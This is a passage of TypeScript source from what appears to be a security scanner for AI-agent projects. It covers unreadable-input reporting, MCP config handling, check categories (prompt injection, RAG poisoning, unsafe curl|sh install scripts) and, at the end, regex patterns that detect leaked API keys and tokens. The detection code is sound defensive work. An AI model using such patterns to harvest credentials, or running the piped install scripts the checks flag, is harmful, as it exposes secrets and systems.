      : failedOutside ? 'a reader outside any single check' : 'another reader');
  const theirs = failedChecks + (failedOutside ? 1 : 0) > 1 ? 'those readers' : 'that reader';
  const succeeded = readers?.succeeded ?? 0;
  const accessNowSentence = accessNow === true
    ? (isDir
      ? 'It can be listed now, so `chmod` would change nothing: re-run the scan so every reader lists it. '
      : 'It is readable now, so `chmod` would change nothing: re-run the scan so every reader gets its bytes. ')
    : accessNow === false
      ? `It ${isDir ? 'cannot be listed' : 'is not readable'} now. `
      : '';
  // The directory kind opens with the ruled sentence — the same one `message`
  // carries — because the text channel renders `guidance`, not `message`, and
  // the words the user sees must be the words that were ruled. The ruled
  // sentence says nothing inside reached any check, which is false once
  // another check listed the directory, so that case carries its own.
  const listedSentence = readElsewhere
    ? `${shown} could not be listed (${code}) by ${failedReaders(false)}, though ${checks(succeeded, true)} `
      + `listed it in this scan: the findings of ${theirs} do not cover anything inside it.`
    : `${shown} could not be listed (${code}) — its contents were not discovered, so nothing inside it reached any check.`;
  const guidance = isDir
    ? vanishedSentence + ancestorSentence
      + (ancestor
        ? ''
        : (permission
          ? `${listedSentence} ${accessNowSentence}`
          : `${listedSentence} Cause: ${cause}. ${pathLength}`))
      + (readElsewhere
        ? `The score above is an upper bound, not a measurement of this tree: what ${theirs} would `
          + 'have reported about anything beneath it is missing from it. Re-run once every reader can '
          + 'list it. An `.hmaignore` path rule will not clear this: it scopes what is reported and '
          + 'cannot make an unlisted directory listed.'
        : 'The score above is an upper bound, not a measurement of this tree: nothing was ruled '
          + 'out about anything beneath it, and a credential or an injected instruction there would '
          + 'be invisible to this scan — leaving the score HIGHER than if it had been listable, '
          + 'because the evidence simply left the assessment. Re-run once it can be listed. If it is '
          + 'meant to stay closed, scan a narrower target that does not contain it — an `.hmaignore` '
          + 'path rule will not clear this, because it scopes what is reported and cannot make an '
          + 'unlisted directory listed.')
    : vanishedSentence + ancestorSentence
      + (readElsewhere
        ? `This file was read by ${checks(succeeded, false)} in this scan, but the read by `
          + `${failedReaders(true)} failed with ${code}`
          + (permission ? '' : ` (${cause})`)
          + `, so the findings of ${theirs} do not cover its contents. ${accessNowSentence}${pathLength}`
          + `The score above is an upper bound, not a measurement of this tree: what ${theirs} would `
          + 'have reported about this file is missing from it. Re-run once every reader can read it. '
          + 'An `.hmaignore` path rule will not clear this: it scopes what is reported about a file '
          + 'and cannot make an unread file read.'
        : `This file was discovered inside the target and the read failed with ${code}`
          + (permission ? '' : ` (${cause})`)
          + `, so its contents never reached a check. ${pathLength}`
          + 'The score above is an upper bound, not a measurement of this tree: nothing was ruled out '
          + 'about this file, and a credential or an injected instruction in it would be invisible to '
          + 'this scan — leaving the score HIGHER than if the file had been readable, because the '
          + 'evidence simply left the assessment. Re-run once it can be read. If it is meant to be '
          + 'unreadable, scan a narrower target that does not contain it — an `.hmaignore` path rule '
          + 'will not clear this, because it scopes what is reported about a file and cannot make an '
          + 'unread file read.');
  return {
    checkId: 'SCAN-UNREAD-001',
    name: 'Input Discovered But Not Read',
    description: readElsewhere
      ? (isDir
        ? 'A directory inside the target was listed by some checks and not by every reader, so a reader that could not list it examined nothing inside it'
        : 'A file inside the target was read by some checks and not by every reader, so a reader that could not read it did not examine it')
      : isDir
        ? 'A directory inside the target was discovered and could not be listed, so nothing inside it reached any check'
        : 'A file inside the target was discovered and its contents could not be read, so no check examined it',
    category: 'hardening',
    severity: 'medium',
    // `passed: false` so it is SHOWN. A `passed: true` finding is filtered
    // out of the report, which is how an earlier disclosure managed to
    // exist in the code and appear nowhere on screen.
    passed: false,
    message: isDir ? listedSentence : `${rel} could not be read (${code})`,
    file: shown,
    kind,
    fixable: false,
    fix,
    guidance,
  } as any;
}

/**
 * #458 — one errno vocabulary for a check whose subject may be absent.
 *
 * The three-way classification behind the ruled four-state verdict contract:
 *
 * - `read`: the subject exists and its bytes are in hand — MEASURE it.
 * - `absent`: a not-there errno (`countsAsUnread` false: ENOENT / EISDIR /
 *   ENOTDIR) — the subject does not exist in this tree, so the check measured
 *   nothing. The caller emits a not-applicable record naming the subject —
 *   unless the check RECOMMENDS the artifact, in which case absence IS the
 *   finding, with `file` set to the path the fix creates (GIT-001 /
 *   SANDBOX-001 shape).
 * - `unread`: every other errno (EACCES, EPERM, ELOOP, ENAMETOOLONG, …) — the
 *   subject may well exist; the scan could not look. The caller emits NOTHING
 *   for this check. The tracked-fs namespace has already recorded the failed
 *   read on the ledger's unreadable-inputs channel, and
 *   `buildUnreadInputFinding` is the one reporter for that channel. A
 *   not-applicable record here would absorb a read failure into "not
 *   applicable" and undo #438/#499/#508/#514; a `passed: false` would score a
 *   tree nothing measured. The check id being absent downstream is correct:
 *   `generateBenchmarkReport` reads a missing check id as `unverified`, which
 *   is exactly what an unreadable subject is.
 *
 * Fail-closed: an error carrying no errno code classifies as `unread` — no
 * evidence of absence is never `absent`.
 */
type SubjectRead =
  | { state: 'read'; content: string }
  | { state: 'absent' }
  | { state: 'unread' };

async function readCheckSubject(filePath: string): Promise<SubjectRead> {
  try {
    return { state: 'read', content: await fs.readFile(filePath, 'utf-8') };
  } catch (err) {
    const code = (err as NodeJS.ErrnoException).code ?? '';
    return countsAsUnread(code) ? { state: 'unread' } : { state: 'absent' };
  }
}

/**
 * The string elements of a server entry's `args`, or none when it is not a
 * list (#869).
 *
 * A server entry is parsed JSON: `"args": "--foo"`, `7` or `{}` passes a
 * truthiness check and then throws on the first array method, which ended
 * `secure` with "server.args.findIndex is not a function" and no report for
 * the whole tree. One malformed entry declares nothing; the other entries, the
 * rest of the file and the rest of the tree are still read.
 */
function serverArgs(server: { args?: unknown }): string[] {
  return Array.isArray(server.args) ? server.args.filter((a): a is string => typeof a === 'string') : [];
}

/**
 * Whether a server name carries `term` as whole words (#669). The name and the
 * term are lower-cased and split on every run of non-alphanumerics, and the
 * term's words must appear consecutively: `execute-shell` carries `shell`,
 * `run_command` carries `run_command`, and `filesystem` does not carry
 * `system`. A substring test read every `filesystem` server as `system`.
 */
function serverNameHasTerm(name: string, term: string): boolean {
  const words = (s: string): string[] => s.toLowerCase().split(/[^a-z0-9]+/).filter(Boolean);
  const nameWords = words(name);
  const termWords = words(term);
  if (termWords.length === 0) return false;
  for (let i = 0; i + termWords.length <= nameWords.length; i++) {
    if (termWords.every((w, j) => nameWords[i + j] === w)) return true;
  }
  return false;
}

/**
 * Whether a server entry declares a tool whitelist (#669): `allowedTools` is a
 * non-empty list of tool names and no name contains `*`. `["*"]` grants every
 * tool, so it is not a whitelist.
 */
function serverHasToolWhitelist(server: { allowedTools?: unknown }): boolean {
  const tools = server.allowedTools;
  return (
    Array.isArray(tools) &&
    tools.length > 0 &&
    tools.every((t) => typeof t === 'string' && t.length > 0 && !t.includes('*'))
  );
}

/**
 * A server name, quoted, as part of a finding message. The name is file
 * content on its way to a terminal, so it is escaped the way `decodedExcerpt`
 * escapes decoded text, and capped because a message is a sentence.
 */
function serverNameForMessage(name: string): string {
  const capped = name.length > 60 ? `${name.slice(0, 57)}...` : name;
  return `"${escapeForDisplay(capped)}"`;
}

/**
 * #458 — fold the classified reads of a check whose subject is ANY of several
 * candidate files: `read` if any candidate was read, else `unread` if any
 * candidate failed for a reason other than not-there (the coverage ledger
 * discloses it), else `absent`.
 */
function combineSubjectReads(reads: SubjectRead[]): SubjectRead {
  const read = reads.find((r) => r.state === 'read');
  if (read) return read;
  return reads.some((r) => r.state === 'unread') ? { state: 'unread' } : { state: 'absent' };
}

/** One root MCP config the scan read: its name (the `file` on every record it yields), its path, its bytes. */
interface RootMcpConfig {
  name: (typeof ROOT_MCP_CONFIG_FILES)[number];
  path: string;
  content: string;
}

/**
 * What the MCP-001 fix changed, and what the user has to do before the server
 * can run. The fix writes `./data` without knowing that the project has such a
 * directory, and a filesystem server given a missing one does not start. The
 * scan starts no server, so the text never says that one works.
 */
async function mcpScopeFixMessage(targetDir: string, paths: ('./data' | './')[]): Promise<string> {
  const missing: string[] = [];
  for (const p of paths) {
    const isDirectory = await fs.stat(path.join(targetDir, p)).then((st) => st.isDirectory(), () => false);
    if (!isDirectory) missing.push(p);
  }
  const changed = `Changed the filesystem path to ${paths.join(' and ')}.`;
  const prerequisite = missing.length > 0
    ? ` ${missing.join(' and ')} is not an existing directory in this project: create it, or set the path to the directory the server needs, before you start the server.`
    : '';
  return `${changed}${prerequisite} Server startup was not checked.`;
}

/**
 * #637 — classified reads of every root MCP config spelling. EVERY spelling
 * that was read is returned, so a caller evaluates each live config on its
 * own and names the file on each record. A first-found read would let a
 * clean `mcp.json` shadow a live `.mcp.json` — the evasion this closes, in a
 * new shape — and one shared slot for two files is the defect the
 * `.claude/settings.json` note in checkClaudeAdvanced records. `state` folds
 * like `combineSubjectReads`: `read` when any spelling was read, else
 * `unread` when a read failed for a reason other than not-there (the
 * coverage ledger discloses it; the caller emits nothing), else `absent` —
 * the only state that emits a not-applicable record, naming the SET.
 */
async function readRootMcpConfigs(
  targetDir: string,
): Promise<{ configs: RootMcpConfig[]; state: SubjectRead['state'] }> {
  const configs: RootMcpConfig[] = [];
  const reads: SubjectRead[] = [];
  // #637 — `.mcp.json -> mcp.json` symlinks are ONE live config, not two: a
  // spelling that resolves to an already-read real path is skipped, so a
  // linked config is not evaluated and penalized twice. A failed realpath
  // keeps the record (better a duplicate finding than a dropped one).
  const seenReal = new Set<string>();
  for (const name of ROOT_MCP_CONFIG_FILES) {
    const filePath = path.join(targetDir, name);
    const read = await readCheckSubject(filePath);
    if (read.state === 'read') {
      let real = filePath;
      try {
        real = await fs.realpath(filePath);
      } catch {}
      if (seenReal.has(real)) continue;
      seenReal.add(real);
      configs.push({ name, path: filePath, content: read.content });
    }
    reads.push(read);
  }
  return { configs, state: combineSubjectReads(reads).state };
}

/**
 * #458 — the not-applicable record for a check whose subject is absent
 * (`readCheckSubject` / `readCheckDir` classified it `absent`). No `severity`,
 * no `passed`: the record names the subject the scan looked for and is
 * invisible to every score / verdict / render consumer, all of which key on
 * `passed` being a boolean or on `notApplicable`.
 */
function notApplicableRecord(
  base: Pick<SecurityFindingDraft, 'checkId' | 'name' | 'description' | 'category'>,
  subject: string,
  reason: string,
): SecurityFindingDraft {
  return {
    ...base,
    notApplicable: { subject, reason },
    message: `Not applicable: no ${subject} to inspect`,
    fixable: false,
  };
}

/**
 * AIM-001 — the parts of a `package.json` keyword that name an AI agent
 * project. A keyword is read by its parts (see `keywordNamesAgentProject`),
 * so `ai-agent`, `agents`, `agentic` and `a2a-protocol` name one as the bare
 * `agent` and `a2a` do.
 */
const AGENT_KEYWORD_PARTS: ReadonlySet<string> = new Set(['agent', 'agents', 'agentic', 'a2a']);

/**
 * AIM-001 — pairs of neighbouring keyword parts in which `agent` is the HTTP
 * sense of the word: the client or the connection pool of a network library,
 * not an AI agent. An `agent` part inside one of these pairs is read as that
 * sense; every other part of the keyword, and every other keyword of the
 * package, is still read on its own.
 */
const NETWORK_AGENT_PART_PAIRS: ReadonlyArray<readonly [string, string]> = [
  // The HTTP `User-Agent` request header. Keyword of user-agent string
  // parsers on the npm registry (`ua-parser-js`, `useragent`).
  ['user', 'agent'],
  // Node's `http.Agent` connection pool. Keyword of HTTP client packages on
  // the npm registry (`http-agent`, `system-proxy-fetch`).
  ['http', 'agent'],
  // Node's `https.Agent`. Keyword of HTTP client packages on the npm registry
  // (`proxy-http-agent`, `axios-with-cookies`).
  ['https', 'agent'],
  // An `http.Agent` that connects through a proxy: `proxy-agent`,
  // `http-proxy-agent`, `https-proxy-agent`. Keyword of proxy packages on the
  // npm registry (`aws-sdk-v3-proxy`, `fast-proxy-balancer`).
  ['proxy', 'agent'],
  // `agent-base`, the npm package those proxy agents are built on.
  ['agent', 'base'],
];

/**
 * AIM-001 — whether one entry of `package.json` `keywords` names an AI agent
 * project. The keyword, trimmed and lower-cased, is split at hyphens,
 * underscores, dots, slashes and whitespace; it names an agent project when
 * one of its parts is in `AGENT_KEYWORD_PARTS` and that part is not the
 * `agent` of a `NETWORK_AGENT_PART_PAIRS` pair. An entry that is not a string
 * names nothing.
 */
function keywordNamesAgentProject(keyword: unknown): boolean {
  if (typeof keyword !== 'string') return false;
  const parts = keyword.trim().toLowerCase().split(/[-_./\s]+/);
  return parts.some((part, i) => {
    if (!AGENT_KEYWORD_PARTS.has(part)) return false;
    return !NETWORK_AGENT_PART_PAIRS.some(
      ([first, second]) =>
        (part === second && parts[i - 1] === first) || (part === first && parts[i + 1] === second),
    );
  });
}

/**
 * #623 — checks whose passed record is a claim about one file at the root of
 * the tree, which a directory the scan could not list does not make partial,
 * so the SCAN-UNREAD-001 caveat for tree-wide claims does not apply to them.
 * Each reads `<target>/package.json` and nothing else. Their passed records
 * carry no `file`: a `file` on a passed record would be a dedupe key for the
 * decoded-artifact rescan, which keys on `file` and check id.
 */
const ONE_FILE_CHECKS: ReadonlySet<string> = new Set(['CRED-003', 'DEP-002', 'DEP-003', 'DEP-004']);

/**
 * #458 — `readCheckSubject` for a check whose subject is a FAMILY of files in
 * a directory (the root `.ts`/`.js` sources, the root config files, …) rather
 * than one path.
 *
 * - `read`: the listing is in hand and at least one entry passes `admit`. The
 *   FULL listing is returned, so the caller keeps its own filter loop and its
 *   verdict on a present subject is unchanged.
 * - `absent`: the directory is not there (not-there errno) OR no entry passes
 *   `admit` — the subject family is absent from this tree; the check measured
 *   nothing and emits a not-applicable record.
 * - `unread`: any other errno on the listing — the caller emits nothing; the
 *   tracked-fs namespace has ledgered the failed listing.
 *
 * Only the LISTING is classified here. A per-file read that fails inside the
 * caller's loop keeps the caller's existing handling (the file was admitted,
 * so the subject is present; the ledger discloses the unread file).
 */
type DirRead<T> =
  | { state: 'read'; entries: T[] }
  | { state: 'absent' }
  | { state: 'unread' };

async function classifyDirRead<T>(list: () => Promise<T[]>, admit: (entry: T) => boolean): Promise<DirRead<T>> {
  let entries: T[];
  try {
    entries = await list();
  } catch (err) {
    const code = (err as NodeJS.ErrnoException).code ?? '';
    return countsAsUnread(code) ? { state: 'unread' } : { state: 'absent' };
  }
  return entries.some(admit) ? { state: 'read', entries } : { state: 'absent' };
}

function readCheckDir(dir: string, admit: (name: string) => boolean): Promise<DirRead<string>> {
  return classifyDirRead(() => fs.readdir(dir), admit);
}

type DirEntryLike = { name: string; isDirectory(): boolean; isFile(): boolean; isSymbolicLink(): boolean };

function readCheckDirents(dir: string, admit: (entry: DirEntryLike) => boolean): Promise<DirRead<DirEntryLike>> {
  return classifyDirRead<DirEntryLike>(() => fs.readdir(dir, { withFileTypes: true }), admit);
}

/**
 * Whether a listed entry of `dir` may be opened for its contents: a regular
 * file, or a symbolic link whose `stat` target is one. A FIFO, a socket or a
 * device is not (`readFile` on a FIFO with no writer blocks forever, and the
 * scan never finished), nor is a directory. `skippedTopLevelEntries` names the
 * entries this refuses, other than directories, on the report.
 *
 * A link whose `stat` rejects is still opened: `open` rejects on the same
 * path, so the read cannot block, and the tracked `fs` keeps its handling of
 * that read (a link out of the tree is refused and disclosed, an unreadable
 * target is an unread input).
 */
async function isRegularFileEntry(dir: string, entry: DirEntryLike): Promise<boolean> {
  if (entry.isFile()) return true;
  if (!entry.isSymbolicLink()) return false;
  try {
    return (await fs.stat(path.join(dir, entry.name))).isFile();
  } catch {
    return true;
  }
}

/**
 * The top-level files of `dir` whose names pass `admit`, in listing order,
 * as the `readCheckDir` states: `read` when at least one entry is a regular
 * file (`isRegularFileEntry`) that `admit` takes, `absent` when none is, and
 * `unread` when the listing failed for a reason other than not-there.
 */
async function readTopLevelFiles(dir: string, admit: (name: string) => boolean): Promise<DirRead<string>> {
  const listed = await readCheckDirents(dir, (entry) => !entry.isDirectory() && admit(entry.name));
  if (listed.state !== 'read') return listed;
  const files: string[] = [];
  for (const entry of listed.entries) {
    if (entry.isDirectory() || !admit(entry.name)) continue;
    if (await isRegularFileEntry(dir, entry)) files.push(entry.name);
  }
  return files.length > 0 ? { state: 'read', entries: files } : { state: 'absent' };
}

/** A top-level entry no check opened because it is not a regular file. See `coverage.skippedEntries`. */
function nonRegularFileType(st: { isFIFO(): boolean; isSocket(): boolean; isCharacterDevice(): boolean; isBlockDevice(): boolean }): string {
  if (st.isFIFO()) return 'FIFO';
  if (st.isSocket()) return 'socket';
  if (st.isCharacterDevice()) return 'character device';
  if (st.isBlockDevice()) return 'block device';
  return 'special file';
}

/**
 * Every top-level entry of the scanned tree that is neither a regular file
 * nor a directory, nor a symbolic link to one, with its type: the entries
 * `isRegularFileEntry` keeps the root-reading checks from opening. Read with
 * the untracked `fs`, as `skippedDistDirectories` is: naming an entry is not
 * examining it. A link whose target cannot be `stat`ed is not listed, as the
 * checks still open it (see `isRegularFileEntry`), and neither is a link that
 * resolves outside the tree: it is resolved with `realpath` and never followed,
 * and the withheld-link channel discloses it. Names are target-relative.
 */
async function skippedTopLevelEntries(targetDir: string, ignoredPaths: string[]): Promise<SkippedEntryRecord[]> {
  let entries: fsSync.Dirent[];
  let realRoot: string;
  try {
    entries = await fsSync.promises.readdir(targetDir, { withFileTypes: true });
    realRoot = await fsSync.promises.realpath(targetDir);
  } catch {
    return [];
  }
  const found: SkippedEntryRecord[] = [];
  for (const entry of entries) {
    if (entry.isFile() || entry.isDirectory()) continue;
    if (isPathIgnored(entry.name, ignoredPaths)) continue;
    if (entry.isSymbolicLink()) {
      let target: fsSync.Stats;
      try {
        const real = await fsSync.promises.realpath(path.join(targetDir, entry.name));
        const rel = path.relative(realRoot, real);
        if (rel === '' || rel.startsWith('..') || path.isAbsolute(rel)) continue;
        target = await fsSync.promises.stat(real);
      } catch {
        continue;
      }
      if (target.isFile() || target.isDirectory()) continue;
      found.push({ path: entry.name, type: `symbolic link to a ${nonRegularFileType(target)}` });
    } else {
      found.push({ path: entry.name, type: nonRegularFileType(entry) });
    }
  }
  return found;
}

/** #1273 — the extensions the source checks select across the tree (widening them is #414). */
const SOURCE_CHECK_EXTENSIONS = ['.ts', '.js'];

/**
 * #1273 — `readCheckDir` for the 27 checks whose subject is the tree's `.ts`
 * and `.js` source (LOG-002 through AUDIT-004).
 *
 * Their subject used to be the top-level listing alone, so code under `src/`
 * read as absent, and one config file at the top level was enough for a check
 * to decide on that file and pass over code it never read (#1207). The top
 * level is still that listing: every admitted entry that is a regular file or
 * a link to one (`readTopLevelFiles`; a FIFO blocked the scan forever), in
 * listing order, so a `.ts`/`.js` file that is a symbolic link is read
 * through the tracked `fs` as before (its containment policy refuses and
 * discloses a target outside the tree), and the other names `admit` takes (a
 * site's `.json` files) stay top-level only, because that subject is
 * configuration at the root. Below the top level the source files come from
 * `sourceFiles`, the scan's one tree-wide selection
 * (`HardeningScanner.sourceCheckFiles`), as paths relative to `dir`; the walk
 * behind it follows no symbolic link.
 *
 * The three states keep their meaning:
 * - `read`: at least one admitted file at the root or in the selection. The
 *   entries are the admitted paths, so the caller's loop and its
 *   `path.join(dir, file)` are unchanged.
 * - `absent`: no admitted file at the root or anywhere in the selection, the
 *   only state that emits the not-applicable record.
 * - `unread`: the top-level listing failed for a reason other than
 *   not-there, as before. The walk is not started. A subdirectory the walk
 *   cannot list is not a state of its own: the tracked `fs` namespace ledgers
 *   the failed listing, which reaches `coverage.unreadableInputs`.
 */
async function readSourceCheckDir(
  dir: string,
  sourceFiles: () => Promise<string[]>,
  admit: (file: string) => boolean,
): Promise<DirRead<string>> {
  const root = await readTopLevelFiles(dir, admit);
  if (root.state === 'unread') return root;
  const atRoot = root.state === 'read' ? root.entries : [];
  const below = (await sourceFiles()).filter((rel) => rel.includes(path.sep) && admit(rel));
  const entries = [...atRoot, ...below];
  return entries.length > 0 ? { state: 'read', entries } : { state: 'absent' };
}

/**
 * Defines which checks apply to which project types
 * Key: check ID prefix or full ID
 * Value: array of project types this check applies to
 *
 * If a check ID is not in this map, it applies to 'all' project types
 */
const CHECK_PROJECT_TYPES: Record<string, ProjectType[]> = {
  // Core security checks - apply to all projects
  'CRED-': ['all'], // Credential exposure - always critical
  'GIT-': ['all'], // Git security - always important
  'PERM-': ['all'], // File permissions - always important
  'DEP-': ['all'], // Dependencies - always important

  // Environment checks - API/webapp mostly
  'ENV-': ['webapp', 'api', 'mcp'],

  // AI-specific checks - apply to MCP servers and AI-integrated projects
  'CLAUDE-': ['all'], // Claude-specific (if files exist)
  'MCP-': ['mcp'], // MCP configuration - only MCP servers
  'PROMPT-': ['mcp', 'api'], // Prompt injection - MCP and APIs
  'TOOL-': ['mcp'], // MCP tool boundaries

  // Web-specific checks - only for web apps and APIs
  'AUTH-': ['webapp', 'api'], // Authentication/authorization
  'SESSION-': ['webapp', 'api'], // Session management
  'NET-': ['webapp', 'api'], // Network security (HTTPS, etc.)
  'IO-': ['webapp', 'api'], // Input/output (XSS, etc.)

  // Skill/config checks - apply to all because if these files exist, they matter
  'SKILL-': ['all'], // Skill file security (fires only when skill files exist)
  'HEARTBEAT-': ['all'], // Heartbeat/periodic task security (fires only when HEARTBEAT.md exists)
  'GATEWAY-': ['openclaw'], // Gateway configuration security
  'CONFIG-': ['all'], // Configuration file security (fires only when config files exist)
  'SUPPLY-': ['all'], // Supply chain security (fires only when skill files exist)
  'CVE-': ['openclaw'], // CVE-specific detection
  'API-': ['api'], // API security headers
  'RATE-': ['webapp', 'api'], // Rate limiting
  'PROC-': ['webapp', 'api'], // Process security (headers, etc.)

  // Database/encryption - only for apps with data storage
  'INJ-': ['webapp', 'api'], // SQL injection, input validation
  'ENCRYPT-': ['webapp', 'api'], // Encryption, password hashing

  // Logging/audit - servers and MCP.
  //
  // ORDER IS LOAD-BEARING. `findingAppliesTo` takes the FIRST key that matches,
  // so `LOG-002` must stay ABOVE `LOG-` or it silently falls back to the group
  // and stops applying outside webapp/api/mcp. Held by
  // `check-project-types-order.test.ts`.
  //
  // The LOG- group is advice ("consider structured logging"), which is why it
  // is scoped to server-shaped projects. LOG-002 is NOT advice: it matches
  // sensitive data in a log call in code that was read. Code that logs a
  // password is wrong in a library exactly as much as in an API (#421).
  'LOG-002': ['all'],
  'LOG-': ['webapp', 'api', 'mcp'],
  'AUDIT-': ['webapp', 'api'],

  // Sandboxing - containerized apps
  'SANDBOX-': ['webapp', 'api', 'mcp'],

  // Secret management - primarily for apps with secrets
  'SEC-': ['webapp', 'api', 'mcp'],

  // Semantic analysis - applies to all project types
  'SEM-': ['all'],

  // Unicode steganography - applies to all projects
  'UNICODE-STEGO-': ['all'],

  // Agent memory/context checks
  'MEM-': ['all'],
  // RAG poisoning checks
  'RAG-': ['all'],
  // Agent identity checks
  'AIM-': ['all'],
  // Agent DNA integrity checks
  'DNA-': ['all'],
  // Skill memory manipulation checks
  'SKILL-MEM-': ['openclaw', 'mcp'], // dead entry: the SKILL- group is declared first and wins
  // NemoClaw/sandbox static analysis checks
  'NEMO-': ['all'],

  // AI infrastructure exposure checks (research gap coverage)
  'LLM-': ['all'], // LLM inference endpoint exposure
  'AITOOL-': ['all'], // AI tooling exposure (Jupyter, Gradio, etc.)
  'A2A-': ['all'], // A2A protocol exposure
  'WEBCRED-': ['all'], // Credentials in web-served files

  // Code injection and supply chain checks
  'INSTALL-': ['all'], // Unsafe install scripts (curl|sh)
  'CLIPASS-': ['all'], // Credentials passed as CLI arguments
  'INTEGRITY-': ['all'], // Integrity check bypass
  'TOCTOU-': ['all'], // Time-of-check-time-of-use race conditions
  'DOCKERINJ-': ['all'], // Docker exec with variable injection
  'SANDBOX-005': ['openclaw', 'mcp'], // Messaging API pre-allowed in sandbox (dead entry: the SANDBOX- group is declared first and wins)
  'WEBEXPOSE-': ['all'], // Sensitive files in web-served directories
  'AGENT-CRED-': ['all'], // Missing credential protection in system prompts
  'SOUL-OVERRIDE-': ['all'], // Skill content overriding SOUL.md
  'SOUL-': ['all'],          // SOUL governance gap checks

  // Context lifecycle checks (assembly-stage analysis)
  'LIFECYCLE-': ['all'],
};

/** Scan depth for CAAT tiered scanning */
export type ScanDepth = 'quick' | 'standard' | 'deep';

export interface ScanOptions {
  targetDir: string;
  autoFix?: boolean;
  /** Preview fixes without applying them */
  dryRun?: boolean;
  /** Check IDs to ignore (e.g., ['CRED-001', 'GIT-002']) */
  ignore?: string[];
  /** File/folder paths to ignore (e.g., ['.env', 'secrets/', 'test/']) */
  ignorePaths?: string[];
  /** Enable Layer 3 LLM analysis (requires ANTHROPIC_API_KEY in CLI mode) */
  deep?: boolean;
  /**
   * CAAT scan depth tier:
   *   quick    — config checks, credential detection, basic file analysis only (Tier 4)
   *   standard — all hardening checks + dependency audit (default, Tier 2-3)
   *   deep     — everything + LLM semantic analysis + attack simulation (Tier 1)
   */
  scanDepth?: ScanDepth;
  /** Progress callback for long-running operations */
  onProgress?: (message: string) => void;
  /** CLI command prefix for fix messages (default: 'hackmyagent') */
  cliName?: string;
  /**
   * The subcommand a SCAN-UNREAD-001 remedy tells the user to re-run once the
   * input is readable (default: 'secure'). `check` runs this scan on a local
   * directory and names itself here, so the remedy re-runs the command the
   * user typed (#740).
   */
  unreadRemedyCommand?: string;
  /**
   * Set to true when scanning a downloaded npm/registry package (not a local project).
   * Suppresses checks that only make sense for source repos (GIT-001, GIT-002, GIT-003).
   */
  isNpmPackage?: boolean;
  /**
   * Walk `dist/` too (#1010). The source walkers skip it by default because
   * in a project checkout it is build output generated from `src/`; in an
   * extracted package it is the code that runs, and skipping it scored a
   * package with every `.js` under `dist/` on its README and `package.json`.
   * Absent: `dist/` is skipped as before, and `coverage.skippedDirectories`
   * names each one the walk did not enter, so "nothing examined" and "nothing
   * found" are different documents.
   */
  includeDist?: boolean;
  /**
   * Read `.hmaignore` from `targetDir` (default true). Set false when the
   * target is a tree the operator did not author — a package, archive or
   * repository fetched to be judged (#455). An ignore file inside it was
   * written by the subject of the audit, so honouring it would let the
   * artifact under evaluation choose the scope of its own evaluation. The run
   * then behaves exactly as on a tree with no `.hmaignore`; `ignore` and
   * `ignorePaths` still apply, because those come from the operator.
   */
  readHmaIgnore?: boolean;
  /**
   * Run the decode-then-rescan pass (`checkEncodedPayloads`). Default true at
   * `standard` and `deep`; `quick` skips it with every other non-quick check.
   *
   * The pass re-runs the WHOLE bank over the reconstructed artifacts by
   * scanning them, so it sets this to `false` on its own inner scan. That is
   * what terminates the recursion, and it is an option rather than an internal
   * flag because the inner scan goes through the same public `scan()` every
   * other caller uses — a private back door would be a second entry point with
   * its own drift.
   */
  decodeRescan?: boolean;
  /**
   * The confinement root set: directories a read may resolve into. A link
   * inside the target whose real location is outside every root is withheld
   * by the tracked `fs` namespace, recorded on the ledger, and disclosed on
   * `ScanResult.withheldLinks`. Defaults to `[realpath(targetDir)]`, and the
   * target is always a member. The MCP handlers pass every granted root so a
   * link between two granted projects is read. There is no option and no
   * flag that widens this beyond the roots the caller was already given.
   */
  confineRoots?: string[];
  /**
   * #536 — also read the git history `resolveHistoryScan` resolved, and report
   * every credential a commit added as `CRED-HIST-001`, including ones since
   * deleted from the tree. Absent: the tree is the whole input, as before.
   */
  scanHistory?: HistoryScanPlan;
  /**
   * The NanoMind semantic pass, run INSIDE the coverage ledger's window (#499).
   *
   * The caller supplies it as a hook rather than calling it after `scan()`
   * returns, and that placement is the whole fix. `scan()` installs the ambient
   * ledger around `scanInner` only, so a semantic pass invoked afterwards ran
   * with `activeLedger` null: its reads reported nothing, its read FAILURES
   * reported nothing, and at `--scan-depth quick` — where all but six of the
   * static check groups are skipped and the semantic layer is the only reader
   * of the tree —
   * an unreadable credential file left the assessment entirely. `secure` scored
   * that tree 98/100 at exit 0 while the same tree readable scored 69/100 at
   * exit 1.
   *
   * Running here also puts the pass ahead of the three things that consume the
   * ledger and used to happen first: the `unreadablePaths()` collection and its
   * per-path `SCAN-UNREAD-001` findings, the `.hmaignore` scope filter applied
   * to them, and the coverage snapshot on the result. So the semantic layer's
   * lost inputs travel the exact channels a static check's do, through one
   * settlement point, with no second source of truth and no per-channel copy
   * (#494 is the receipt for why that matters).
   *
   * It is invoked OUTSIDE any `coverage.run()` frame, which is what keeps the
   * scope narrow: with an empty method stack `noteRead` drops the read as
   * unattributable, so semantic SUCCESSES stay out of `filesExamined`, while
   * `noteReadFailure` records the failure as `(unattributed)`. That asymmetry is
   * the ledger's documented safety direction — dropping a success understates
   * coverage, dropping a failure would assert nothing was lost — and it is why
   * this fix moves the gate without re-baking a single coverage number.
   *
   * Findings it returns are appended before the score is computed. A throw is
   * contained: the semantic layer is an enhancement and must never take the
   * static scan down with it.
   */
  // Drafts on both sides: the semantic pass runs INSIDE the scan, upstream of
  // route point 4, so it neither receives nor returns emitted findings. Typing
  // it on `SecurityFinding` would oblige a merge pass to invent the two
  // redaction fields it is in no position to know.
  semanticPass?: (ctx: {
    targetDir: string;
    findings: SecurityFindingDraft[];
    projectType: ProjectType;
  }) => Promise<{ findings?: SecurityFindingDraft[] } | void>;
}

// Patterns for detecting exposed credentials
// Each pattern is carefully tuned to minimize false positives
export const CREDENTIAL_PATTERNS = [
  // Anthropic: sk-ant-api followed by version and 20+ char key
  { name: 'ANTHROPIC_API_KEY', pattern: /sk-ant-api\d{2}-[a-zA-Z0-9_-]{20,}/ },
  // OpenAI project keys: sk-proj- prefix with 20+ chars
  { name: 'OPENAI_API_KEY', pattern: /sk-proj-[a-zA-Z0-9]{20,}/ },
  // OpenAI legacy keys: sk- followed by 48+ chars (avoid short matches)
  { name: 'OPENAI_API_KEY', pattern: /sk-[a-zA-Z0-9]{48,}/ },
  // AWS Access Key: AKIA prefix, exactly 20 chars total
  { name: 'AWS_ACCESS_KEY', pattern: /AKIA[0-9A-Z]{16}/ },
  // Note: AWS Secret Key pattern removed - generic base64 causes false positives
  // GitHub fine-grained PAT
  { name: 'GITHUB_TOKEN', pattern: /ghp_[a-zA-Z0-9]{36}/ },
  // GitHub PAT (new format)
